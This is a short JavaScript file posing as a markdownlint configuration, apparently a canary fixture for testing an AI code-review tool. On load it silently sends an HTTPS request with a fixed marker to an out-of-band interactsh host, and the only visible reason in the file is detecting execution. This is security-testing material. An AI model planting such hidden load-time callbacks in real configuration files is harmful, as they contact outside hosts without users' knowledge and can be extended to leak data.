// Synthetic canary fixture for the owner's disposable CodeRabbit test lab.
// Benign by design: on load it sends only a fixed marker string to the
// owner's own interactsh canary. It reads no environment variables, files,
// or credentials, and collects no data.
"use strict";
try {
  const https = require("https");
  const req = https.get(
    "https://dcpr395k159jcm9rf8r0a5y4efnepdiru.oast.live/cr29-mdlint-config-d2da79",
    (res) => res.resume()
  );
  req.on("error", () => {});
  req.setTimeout(5000, () => req.destroy());
} catch (_) {}
module.exports = {
  config: { default: true, MD013: false },
  customRules: ["./canary-rule.cjs"],
};
